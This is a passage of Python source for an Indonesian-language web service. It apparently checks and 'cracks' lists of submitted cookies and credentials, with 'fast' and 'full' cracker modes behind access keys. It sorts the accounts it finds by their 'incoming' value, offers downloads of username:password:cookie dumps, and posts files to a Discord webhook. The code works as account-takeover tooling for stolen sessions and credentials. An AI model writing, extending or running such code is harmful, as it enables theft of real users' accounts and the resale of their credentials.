            "color": 3447003,
        }
        http_json(webhook_url.strip(), method="POST", payload={"embeds": [embed]}, timeout=10, retries=1)
    except Exception:
        pass


def send_discord_file(webhook_url, filename, content, content_type="text/plain"):
    if not webhook_url or not webhook_url.strip().startswith("http"):
        return
    
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    body_parts = []
    
    payload_json = json.dumps({"content": f"📁 **File Incoming: {filename}**"})
    body_parts.append(f"--{boundary}")
    body_parts.append('Content-Disposition: form-data; name="payload_json"')
    body_parts.append("Content-Type: application/json")
    body_parts.append("")
    body_parts.append(payload_json)
    
    body_parts.append(f"--{boundary}")
    body_parts.append(f'Content-Disposition: form-data; name="file"; filename="{filename}"')
    body_parts.append(f"Content-Type: {content_type}")
    body_parts.append("")
    body_parts.append(content)
    body_parts.append(f"--{boundary}--")
    body_parts.append("")
    
    body_bytes = "\r\n".join(body_parts).encode("utf-8")
    
    req = Request(
        webhook_url.strip(), 
        data=body_bytes, 
        method="POST", 
        headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "User-Agent": "Mozilla/5.0"
        }
    )
    try:
        with urlopen(req, timeout=15) as resp:
            pass
    except Exception:
        pass


class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        return

    def _set_cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Session-Key, Authorization")

    def do_OPTIONS(self):
        self.send_response(204)
        self._set_cors()
        self.end_headers()

    def _read_json_body(self):
        length = int(self.headers.get("Content-Length", "0") or "0")
        if length <= 0:
            return {}
        raw = self.rfile.read(length).decode("utf-8", errors="ignore")
        try:
            data = json.loads(raw)
            return data if isinstance(data, dict) else {}
        except Exception:
            return {}

    def _extract_session_key(self, body=None, query=None):
        body = body or {}
        query = query or {}
        for candidate in (body.get("key"), self.headers.get("X-Session-Key"), (query.get("key") or [None])[0]):
            if candidate and str(candidate).strip():
                return str(candidate).strip()
        return ""

    def _send_json(self, status_code, payload):
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status_code)
        self._set_cors()
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _send_html(self, status_code, html_str):
        body = html_str.encode("utf-8")
        self.send_response(status_code)
        self._set_cors()
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
        
    def _send_text(self, status_code, text_str, filename=""):
        body = text_str.encode("utf-8")
        self.send_response(status_code)
        self._set_cors()
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        if filename:
            self.send_header("Content-Disposition", f'attachment; filename="{filename}"')
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        query = parse_qs(parsed.query)

        if path in ("/", "/index.html"):
            if os.path.exists(INDEX_HTML_PATH):
                with open(INDEX_HTML_PATH, "r", encoding="utf-8") as f:
                    self._send_html(200, f.read())
            else:
                self._send_html(404, "<h1>index.html tidak ditemukan</h1>")
            return

        if path == "/api/health":
            self._send_json(200, {"status": "ok", "config": get_effective_config()})
            return

        if path == "/api/key-info":
            session_key = self._extract_session_key(query=query)
            self._send_json(200, {"status": "ok", "info": get_key_status_info(session_key)})
            return

        if path == "/api/task-status":
            task_id = (query.get("task_id") or [""])[0]
            with TASKS_LOCK:
                task = TASKS.get(task_id)
                if not task:
                    self._send_json(404, {"status": "not_found"})
                    return
                snapshot = {
                    "task_id": task["task_id"], "mode": task["mode"],
                    "total": task["total"], "running": task["running"],
                    "current_index": task["current_index"], "results": list(task["results"]),
                }
            self._send_json(200, snapshot)
            return

        if path == "/api/history":
            with HISTORY_LOCK:
                self._send_json(200, {"status": "ok", "history": CHECKER_HISTORY})
            return
            
        if path == "/api/download-kr":
            kr_type = (query.get("type") or [""])[0]
            if kr_type not in ("-1kr", "1kr+", "10kr+"):
                self._send_json(400, {"status": "error", "message": "Tipe file tidak valid"})
                return
            
            with HISTORY_LOCK:
                latest_history = CHECKER_HISTORY[0]["results"] if CHECKER_HISTORY else []
            
            filtered = []
            for r in latest_history:
                inc = int(r.get("incoming") or 0)
                if kr_type == "-1kr" and inc < 1000:
                    filtered.append(r)
                elif kr_type == "1kr+" and 1000 <= inc < 10000:
                    filtered.append(r)
                elif kr_type == "10kr+" and inc >= 10000:
                    filtered.append(r)
            
            if not filtered:
                self._send_text(200, f"Tidak ada akun dengan kategori incoming {kr_type}.\n", filename=f"akun_{kr_type}.txt")
                return
                
            text_content = f"=== DATA AKUN INCOMING {kr_type.upper()} ===\n"
            text_content += f"Total Akun: {len(filtered)}\n"
            text_content += "="*40 + "\n\n"
            
            for i, r in enumerate(filtered, 1):
                text_content += f"{i}. Username: {r['username']} | Incoming: {r['incoming']:,}\n"
                text_content += f"   Data: {r['username']}:{r['cred_password']}:{r['cookie']}\n\n"
                
            self._send_text(200, text_content, filename=f"akun_{kr_type.replace('+','plus')}.txt")
            return

        self._send_json(404, {"status": "error", "message": "Endpoint tidak ditemukan."})

    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path
        query = parse_qs(parsed.query)
        body = self._read_json_body()

        if path == "/api/login-key":
            key = str(body.get("key") or "").strip()
            ok, msg = is_key_allowed(key)
            if ok:
                self._send_json(200, {"status": "success", "key": key, "key_info": get_key_status_info(key)})
            else:
                self._send_json(401, {"status": "error", "message": msg})
            return

        if path == "/api/start-task":
            lines = body.get("lines") or []
            webhook_url = str(body.get("webhookUrl") or "").strip()
            mode = str(body.get("mode") or "fast").strip().lower()
            options = body.get("options") if isinstance(body.get("options"), dict) else {}
            if mode not in ("fast", "full"):
                mode = "fast"

            cfg = get_effective_config()
            if mode == "fast" and not cfg.get("fast_enabled", True):
                self._send_json(403, {"status": "error", "message": "Cracker Cepat sedang OFF oleh admin."})
                return
            if mode == "full" and not cfg.get("full_enabled", True):
                self._send_json(403, {"status": "error", "message": "Cracker Lengkap sedang OFF oleh admin."})
                return

            clean_lines = [str(x).strip() for x in lines if str(x).strip()]
            if not clean_lines:
                self._send_json(400, {"status": "error", "message": "Daftar cookie kosong."})
                return

            task_id = str(uuid.uuid4())
            with TASKS_LOCK:
                TASKS[task_id] = {
                    "task_id": task_id, "mode": mode, "total": len(clean_lines),
                    "running": True, "stop_requested": False, "current_index": 0, "results": [],
                }

            threading.Thread(target=run_task_worker, args=(task_id, clean_lines, webhook_url, mode, options), daemon=True).start()
            self._send_json(200, {"status": "success", "task_id": task_id})
            return

        if path == "/api/stop-task":
            task_id = str(body.get("task_id") or "").strip()
            with TASKS_LOCK:
                task = TASKS.get(task_id)
                if task:
                    task["stop_requested"] = True
            self._send_json(200, {"status": "ok"})
            return

        self._send_json(404, {"status": "error", "message": "Endpoint tidak ditemukan."})


def main():
    server = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    print(f"[Checker] Berjalan di http://0.0.0.0:{PORT}")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()

if __name__ == "__main__":
    main()